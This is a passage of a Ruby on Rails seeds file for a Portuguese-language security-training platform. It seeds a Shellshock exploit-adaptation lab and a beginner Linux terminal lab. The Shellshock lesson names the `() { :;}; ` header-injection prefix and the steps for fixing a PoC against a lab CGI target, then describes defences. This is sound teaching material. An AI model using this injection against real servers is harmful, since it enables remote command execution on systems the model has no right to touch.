    O PoC público plantado em `~/exploits/shellshock.py` está quebrado de propósito, do jeito
    que um exploit da internet chega até você, escrito para outro alvo. Abra, leia os
    comentários `FIXME` e conserte os quatro pontos:

    - `TARGET`, troque pelo IP real do alvo que você achou no recon.
    - `PORT`, o serviço roda em `8088`, não na 80.
    - `CGI_PATH`, o caminho certo é `/cgi-bin/status.sh`.
    - o `payload`, que precisa começar com o prefixo de função `() { :;}; ` antes do comando,
      senão o cabeçalho vira um User-Agent comum e nada executa.

    Depois de consertar, rode o PoC de forma isolada:

    ```bash
    python3 -I ~/exploits/shellshock.py
    ```

    A flag `EFFRONT{...}` aparece na resposta, igual à do curl manual. Entender por que cada
    conserto era necessário é o aprendizado central aqui, não decorar o payload.

    ## Como se defende

    A correção raiz foi no próprio bash, o patch que faz o parser parar no fim da definição de
    função e não executar o que vem depois, por isso manter o bash atualizado resolve a origem.
    Em camadas, não exponha CGI legado, rode o servidor com o menor privilégio possível para que
    um RCE não caia direto como root, e filtre ou normalize cabeçalhos HTTP antes de passá-los
    adiante. A lição de exploit development permanece, um CVE só vira risco real quando alguém
    adapta o PoC ao alvo, e a mesma habilidade serve para o defensor validar se está exposto.
  CVE

  cve_html = Content::MarkdownSanitizer.call(Content::MarkdownParser.call(cve_body))
  LessonVersion.create!(
    lesson: cve_lesson,
    content_raw: cve_body,
    content_html: cve_html,
    checksum: Digest::SHA256.hexdigest(cve_body),
    git_sha: "seed-cve-exploits-development-v1",
    front_matter: cve_lab_extras,
    status: :published
  )
end

# Liga o LabTemplate "Linux Essencial - Sandbox de Terminal" a aula linux-essencial da
# trilha gratis Fundamentos de TI para Segurança. Lab de pratica (nao de exploracao): o
# terminal abre DENTRO da maquina como student (terminal_box=target, shell_user=student) e o
# orquestrador sobe o alvo COM no-new-privileges, pois nao se escala nada
# (allow_privilege_escalation=false). A aula e o modulo nascem em roadmap_trilhas.rb, por isso
# os find_or_create_by! garantem que existam num db:seed limpo de producao.
linux_essencial_lab_extras = {
  "lab" => true,
  "objectives" => [
    "Navegar no sistema de arquivos com pwd, cd e ls, e enxergar arquivos ocultos com ls -a",
    "Ler arquivos de texto com cat, head, tail e less sem medo de quebrar nada",
    "Buscar texto com grep e arquivos com find, e encadear comandos com o pipe para filtrar e contar",
    "Entender permissoes em tres blocos rwx e ajustar as dos proprios arquivos com chmod",
    "Seguir uma missao passo a passo ate um objetivo escondido, ganhando confianca no terminal"
  ],
  "checklist" => [
    "Abrir a aba Lab, iniciar o ambiente e ler o roteiro com cat ~/MISSAO.txt",
    "Navegar pelas pastas com pwd, cd e ls, voltando ao home com cd ~",
    "Listar tudo com ls -la (ou tree -a ~) e achar a pasta oculta .segredos",
    "Ler os arquivos do diario com cat, head e tail ate encontrar a pista",
    "Buscar: contar as linhas de ERRO do log com grep ERRO logs/servidor.log | wc -l e localizar o arquivo da chave com find",
    "Inspecionar permissoes com ls -l, dar chmod +x no script e abrir o cofre lendo a flag EFFRONT{...}"
  ],
  "hints" => [
    "Comece pelo roteiro: cat ~/MISSAO.txt mostra as seis tarefas em ordem. Use pwd para saber onde esta e ls para ver o que ha ao redor.",
    "O ls comum esconde arquivos que comecam com ponto. Rode ls -la (ou tree -a ~) para revelar a pasta oculta .segredos no seu home.",
    "A entrada mais recente do diario, em documentos/diario, deixa uma dica. Leia com cat documentos/diario/2026-01-07.txt.",
    "Para filtrar texto use o pipe: grep ERRO logs/servidor.log | wc -l conta as linhas de erro (sao 7). Para achar o arquivo da chave: find ~ -iname \"*chave*\".",
    "Reta final: ls -la ~/.segredos mostra o bilhete e a subpasta cofre. Leia a flag com cat ~/.segredos/cofre/chave-secreta.txt."
  ],
  "resources" => [
    { "title" => "The Linux Command Line (William Shotts, livro gratuito)", "url" => "https://linuxcommand.org/tlcl.php" },
    { "title" => "Manual do Linux (man pages online)", "url" => "https://man7.org/linux/man-pages/" },
    { "title" => "explainshell - explica qualquer linha de comando", "url" => "https://explainshell.com/" }
  ]
}

mod_fundamentos_redes = CourseModule.find_or_create_by!(slug: "fundamentos-redes") do |m|
  m.title = "Fundamentos de Redes e Sistemas"
  m.position = 0
end

linux_essencial_lesson = Lesson.find_or_create_by!(course_module: mod_fundamentos_redes, slug: "linux-essencial") do |l|
  l.title = "Linux Essencial"
  l.access_level = :free
  l.duration_minutes = 50
  l.xp = 80
  l.status = :published
end

linux_essencial_lesson.update!(lab_type: "Linux Essencial - Sandbox de Terminal")
linux_essencial_version = linux_essencial_lesson.lesson_versions.where(status: :published).order(created_at: :desc).first

if linux_essencial_version
  linux_essencial_fm = linux_essencial_version.front_matter || {}
  unless linux_essencial_fm["lab"] == true
    linux_essencial_version.update!(front_matter: linux_essencial_fm.merge(linux_essencial_lab_extras))
  end
else
  linux_essencial_body = <<~LINUX
    # Linux Essencial

    Linux roda na maioria dos servidores, containers e dispositivos de rede que voce vai
    encontrar no curso, e quase sempre so ha o terminal. Ficar confortavel na linha de
    comando e a base de tudo que vem depois. Nesta aula voce pratica em um terminal Linux
    real e so seu, sem medo de quebrar nada.

    O terminal embutido ja abre dentro de uma maquina Debian amigavel, como o usuario comum
    `student`. Abra a aba **Lab**, inicie o ambiente e espere o terminal conectar. Depois
    leia o roteiro da missao:

    ```bash
    cat ~/MISSAO.txt
    ```

    ## Navegando no sistema de arquivos

    Tres comandos resolvem quase toda a navegacao:

    ```bash
    pwd        # mostra o diretorio atual
    ls         # lista o conteudo do diretorio
    cd pasta   # entra numa pasta (cd ~ volta ao seu home)
    ```

    Caminhos absolutos comecam com `/` e funcionam de qualquer lugar, caminhos relativos
    partem de onde voce esta. O `~` e um atalho para o seu home.

    ## Listando, inclusive o que esta oculto

    Arquivos e pastas que comecam com ponto sao ocultos. O `ls` comum nao os mostra:

    ```bash
    ls -la     # lista tudo, com detalhes, inclusive ocultos
    tree -a ~  # desenha a arvore inteira do home
    ```

    ## Lendo arquivos

    ```bash
    cat arquivo        # mostra o conteudo inteiro
    head -n 5 arquivo  # as primeiras linhas
    tail -n 5 arquivo  # as ultimas linhas
    less arquivo       # abre textos longos (saia com q)
    ```

    ## Buscando e filtrando com pipe

    O `grep` acha texto dentro de arquivos e o `find` acha arquivos pelo nome. O pipe `|`
    encadeia comandos, mandando a saida de um para a entrada do outro:

    ```bash
    grep ERRO logs/servidor.log           # linhas que contem ERRO
    grep ERRO logs/servidor.log | wc -l   # conta essas linhas
    find ~ -iname "*chave*"               # arquivos cujo nome tem "chave"
    ```

    ## Permissoes

    Toda permissao se le em tres blocos `rwx`: dono, grupo e outros. Veja e ajuste as dos
    seus proprios arquivos:

    ```bash
    ls -l arquivo         # mostra as permissoes
    chmod +x script.sh    # da permissao de execucao
    ```

    ## A missao

    O arquivo `~/MISSAO.txt` tem seis tarefas em ordem, da navegacao ate abrir um cofre
    escondido numa pasta oculta do seu home. Ao final ha uma flag `EFFRONT{...}` de
    recompensa, a prova de que voce dominou o basico do terminal. Siga o roteiro com calma,
    cada tarefa pratica um conjunto de comandos da aula.
  LINUX

  linux_essencial_html = Content::MarkdownSanitizer.call(Content::MarkdownParser.call(linux_essencial_body))
  LessonVersion.create!(
    lesson: linux_essencial_lesson,
    content_raw: linux_essencial_body,
    content_html: linux_essencial_html,
    checksum: Digest::SHA256.hexdigest(linux_essencial_body),
    git_sha: "seed-linux-essencial-v1",
    front_matter: linux_essencial_lab_extras,
    status: :published
  )
end

# Rooms (room_mode + tasks): o RoomSeeder vive no rake de rooms, mas o db:seed
# tambem aplica as definicoes aqui para que o deploy (que roda db:seed, nao
# rooms:seed) popule as rooms em producao. Idempotente.
load Rails.root.join("lib/tasks/rooms.rake")
RoomSeeder.seed!(quiet: true)

# Ajustes didaticos (rodam por ultimo, com todas as aulas, trilhas e labs ja
# criados): aula de nivelamento de SQL, front-load do nivelamento nas trilhas de
# entrada, callout de pre-requisito nas aulas web e explicador dos labs. Todos
# idempotentes. O SQL vem antes do front-load para a aula existir ao reordenar.
load File.join(__dir__, "seeds", "nivelamento_sql.rb")
load File.join(__dir__, "seeds", "nivelamento_frontload.rb")
load File.join(__dir__, "seeds", "entry_path_free.rb")
load File.join(__dir__, "seeds", "web_prereq_callouts.rb")
load File.join(__dir__, "seeds", "lab_explainers.rb")
# Fase 2 (aproveitamento de conteudo externo): aulas novas BR + enriquecimento.
load File.join(__dir__, "seeds", "conteudo_br_fase2.rb")
# Fase 3: casos reais do HackerOne ancorando as aulas de vulnerabilidade.
load File.join(__dir__, "seeds", "hackerone_casos.rb")
# Fase 4 (extras de cobertura): aula de logica de negocio + Amass v5 + termo de autorizacao.
load File.join(__dir__, "seeds", "conteudo_fase4_extras.rb")

Rails.logger.debug { "Seeds: #{LearningPath.count} trilhas, #{Lesson.count} aulas, #{CourseModule.count} modulos, #{LabTemplate.count} lab templates, #{InviteCode.count} invite codes, #{Certification.count} certificacoes, #{Challenge.count} challenges" }
